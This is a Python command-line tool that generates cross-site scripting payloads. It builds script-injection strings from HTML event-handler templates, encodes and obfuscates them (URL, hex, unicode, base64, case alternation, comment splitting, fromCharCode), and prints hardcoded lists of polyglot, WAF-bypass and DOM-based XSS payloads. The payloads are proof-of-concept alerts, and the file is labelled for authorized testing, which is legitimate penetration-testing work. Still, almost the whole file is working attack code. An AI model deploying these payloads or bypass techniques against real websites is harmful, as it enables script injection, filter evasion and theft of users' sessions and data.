#!/usr/bin/env python3
"""
XSS Payload Generator
Generate custom XSS payloads with various encoding and obfuscation techniques
For authorized security testing only
"""

import argparse
import urllib.parse
import base64
import html
import json
from typing import List

class PayloadGenerator:
    def __init__(self):
        self.templates = {
            'alert': "alert('{msg}')",
            'alert_num': "alert({num})",
            'alert_domain': "alert(document.domain)",
            'alert_cookie': "alert(document.cookie)",
            'img': '<img src=x onerror="{code}">',
            'svg': '<svg onload="{code}">',
            'script': '<script>{code}</script>',
            'body': '<body onload="{code}">',
            'iframe': '<iframe src="javascript:{code}">',
            'input': '<input onfocus="{code}" autofocus>',
        }

    def generate_basic(self, template: str, msg: str = 'XSS', num: int = 1) -> str:
        """Generate basic payload from template"""
        if template not in self.templates:
            raise ValueError(f"Unknown template: {template}")

        code = self.templates.get('alert', '').format(msg=msg) if msg else self.templates.get('alert_num', '').format(num=num)
        payload = self.templates[template]

        if '{code}' in payload:
            payload = payload.format(code=code)
        elif '{msg}' in payload:
            payload = payload.format(msg=msg)
        elif '{num}' in payload:
            payload = payload.format(num=num)

        return payload

    def encode_url(self, payload: str) -> str:
        """URL encode the payload"""
        return urllib.parse.quote(payload)

    def encode_double_url(self, payload: str) -> str:
        """Double URL encode the payload"""
        return urllib.parse.quote(urllib.parse.quote(payload))

    def encode_html(self, payload: str) -> str:
        """HTML entity encode the payload"""
        return html.escape(payload)

    def encode_hex(self, payload: str) -> str:
        """Hex encode the payload"""
        return ''.join([f'\\x{ord(c):02x}' for c in payload])

    def encode_unicode(self, payload: str) -> str:
        """Unicode encode the payload"""
        return ''.join([f'\\u{ord(c):04x}' for c in payload])

    def encode_base64(self, payload: str) -> str:
        """Base64 encode the payload"""
        return base64.b64encode(payload.encode()).decode()

    def obfuscate_case(self, payload: str) -> str:
        """Randomly alternate case (simple version)"""
        result = []
        upper = False
        for char in payload:
            if char.isalpha():
                result.append(char.upper() if upper else char.lower())
                upper = not upper
            else:
                result.append(char)
        return ''.join(result)

    def obfuscate_comments(self, payload: str) -> str:
        """Insert HTML comments for obfuscation"""
        # Insert comments in script tags
        payload = payload.replace('script', 'scr<!--comment-->ipt')
        payload = payload.replace('onerror', 'one<!---->rror')
        return payload

    def obfuscate_string_concat(self, text: str) -> str:
        """Convert string to JavaScript string concatenation"""
        if len(text) < 2:
            return f"'{text}'"
        mid = len(text) // 2
        return f"'{text[:mid]}'+ '{text[mid:]}'"

    def char_code_encode(self, text: str) -> str:
        """Convert to String.fromCharCode"""
        codes = ','.join([str(ord(c)) for c in text])
        return f"String.fromCharCode({codes})"

    def generate_polyglot(self) -> List[str]:
        """Generate polyglot XSS payloads that work in multiple contexts"""
        polyglots = [
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('XSS')//>\\x3e",
            "'\"--></script><svg onload=alert(1)>",
            "'\"><script>alert(1)</script>",
            "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
        ]
        return polyglots

    def generate_waf_bypass(self) -> List[str]:
        """Generate WAF bypass payloads"""
        bypasses = [
            "<svg/onload=alert(1)>",
            "<img src=x onerror=alert(1)>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<img src=x:alert(1) onerror=eval(src)>",
            "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
            "<script>eval(atob('YWxlcnQoMSk='))</script>",
        ]
        return bypasses

    def generate_dom_xss(self) -> List[str]:
        """Generate DOM-based XSS payloads"""
        dom_payloads = [
            "<script>eval(location.hash.slice(1))</script>",
            "<script>document.write(location.hash.slice(1))</script>",
            "<script>eval(decodeURIComponent(location.search.slice(1)))</script>",
            "<script>document.body.innerHTML=location.hash.slice(1)</script>",
        ]
        return dom_payloads


def main():
    parser = argparse.ArgumentParser(
        description='XSS Payload Generator - For authorized testing only'
    )
    parser.add_argument('--template', '-t', default='alert',
                        choices=['alert', 'alert_num', 'alert_domain', 'alert_cookie',
                                'img', 'svg', 'script', 'body', 'iframe', 'input'],
                        help='Payload template to use')
    parser.add_argument('--message', '-m', default='XSS',
                        help='Message for alert payloads')
    parser.add_argument('--number', '-n', type=int, default=1,
                        help='Number for numeric alert payloads')
    parser.add_argument('--encode', '-e',
                        choices=['url', 'double-url', 'html', 'hex', 'unicode', 'base64', 'none'],
                        default='none',
                        help='Encoding to apply')
    parser.add_argument('--obfuscate', '-o',
                        choices=['case', 'comments', 'concat', 'charcode', 'none'],
                        default='none',
                        help='Obfuscation technique')
    parser.add_argument('--polyglot', action='store_true',
                        help='Generate polyglot payloads')
    parser.add_argument('--waf-bypass', action='store_true',
                        help='Generate WAF bypass payloads')
    parser.add_argument('--dom-xss', action='store_true',
                        help='Generate DOM-based XSS payloads')
    parser.add_argument('--output', help='Output file (default: print to stdout)')

    args = parser.parse_args()

    generator = PayloadGenerator()
    payloads = []

    if args.polyglot:
        payloads.extend(generator.generate_polyglot())
    elif args.waf_bypass:
        payloads.extend(generator.generate_waf_bypass())
    elif args.dom_xss:
        payloads.extend(generator.generate_dom_xss())
    else:
        # Generate basic payload
        payload = generator.generate_basic(args.template, args.message, args.number)

        # Apply obfuscation
        if args.obfuscate == 'case':
            payload = generator.obfuscate_case(payload)
        elif args.obfuscate == 'comments':
            payload = generator.obfuscate_comments(payload)
        elif args.obfuscate == 'concat' and 'alert' in payload:
            # Only works for alert strings
            payload = payload.replace(f"'{args.message}'", generator.obfuscate_string_concat(args.message))
        elif args.obfuscate == 'charcode' and 'alert' in payload:
            payload = payload.replace(f"'{args.message}'", generator.char_code_encode(args.message))

        # Apply encoding
        if args.encode == 'url':
            payload = generator.encode_url(payload)
        elif args.encode == 'double-url':
            payload = generator.encode_double_url(payload)
        elif args.encode == 'html':
            payload = generator.encode_html(payload)
        elif args.encode == 'hex':
            payload = generator.encode_hex(payload)
        elif args.encode == 'unicode':
            payload = generator.encode_unicode(payload)
        elif args.encode == 'base64':
            b64 = generator.encode_base64(payload)
            payload = f"<script>eval(atob('{b64}'))</script>"

        payloads.append(payload)

    # Output results
    if args.output:
        with open(args.output, 'w') as f:
            for p in payloads:
                f.write(p + '\n')
        print(f"[+] Generated {len(payloads)} payload(s) to {args.output}")
    else:
        print("\n[+] Generated Payload(s):")
        print("="*60)
        for p in payloads:
            print(p)
        print("="*60)


if __name__ == '__main__':
    main()
